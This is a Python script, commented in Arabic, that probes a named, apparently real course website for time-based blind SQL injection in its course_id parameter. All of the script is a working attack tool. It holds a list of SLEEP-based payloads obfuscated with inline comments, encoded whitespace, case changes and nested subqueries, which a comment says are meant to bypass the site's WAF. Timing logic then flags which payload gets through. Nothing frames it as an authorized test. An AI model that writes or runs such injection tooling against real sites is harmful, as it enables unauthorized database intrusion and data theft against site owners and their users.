import requests
import time

url = "https://mohamed-saad-elmomaiz.com/view_course.php"
headers = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    "Referer": "https://mohamed-saad-elmomaiz.com/courses.php"
}

# بايلودات متخفية عشان نتجاوز الـ WAF
payloads = [
    "28/**/AND/**/SLEEP(3)",
    "28%09AND%09SLEEP(3)",
    "28%0aAND%0aSLEEP(3)",
    "28 aNd SLEEP(3)",
    "28 AND (SELECT 1 FROM (SELECT(SLEEP(3)))a)",
    "28 AND (CASE WHEN 1=1 THEN 1 ELSE SLEEP(3) END)",
    "28 AND SLEEP(3)#",
    "28 AND SLEEP(3)-- -"
]

print("=== 1. قياس وقت الاستجابة الطبيعي ===")
start = time.time()
requests.get(url, params={"course_id": "28"}, headers=headers)
normal_time = time.time() - start
print(f"الوقت الطبيعي: {normal_time:.2f} ثانية\n")

print("=== 2. محاولة تجاوز الـ WAF (Time-Based) ===")
for p in payloads:
    print(f"--- جاري تجربة: {p} ---")
    try:
        start = time.time()
        # نرسل الطلب مع البايلود
        r = requests.get(url, params={"course_id": p}, headers=headers, timeout=10)
        elapsed = time.time() - start
        
        if elapsed > 2.5:
            print(f"[!!!] نجحنا في تجاوز الحماية! استغرق {elapsed:.2f} ثانية")
            print(f"البايلود: {p}")
            break
        else:
            print(f"فشل (الوقت: {elapsed:.2f} ثانية)")
    except requests.exceptions.Timeout:
        print(f"[!!!] انتهت مهلة الطلب (Timeout) عند البايلود: {p}. هذا يعني نجحنا! السيرفر علق.")
        break
    except Exception as e:
        print(f"خطأ: {e}")
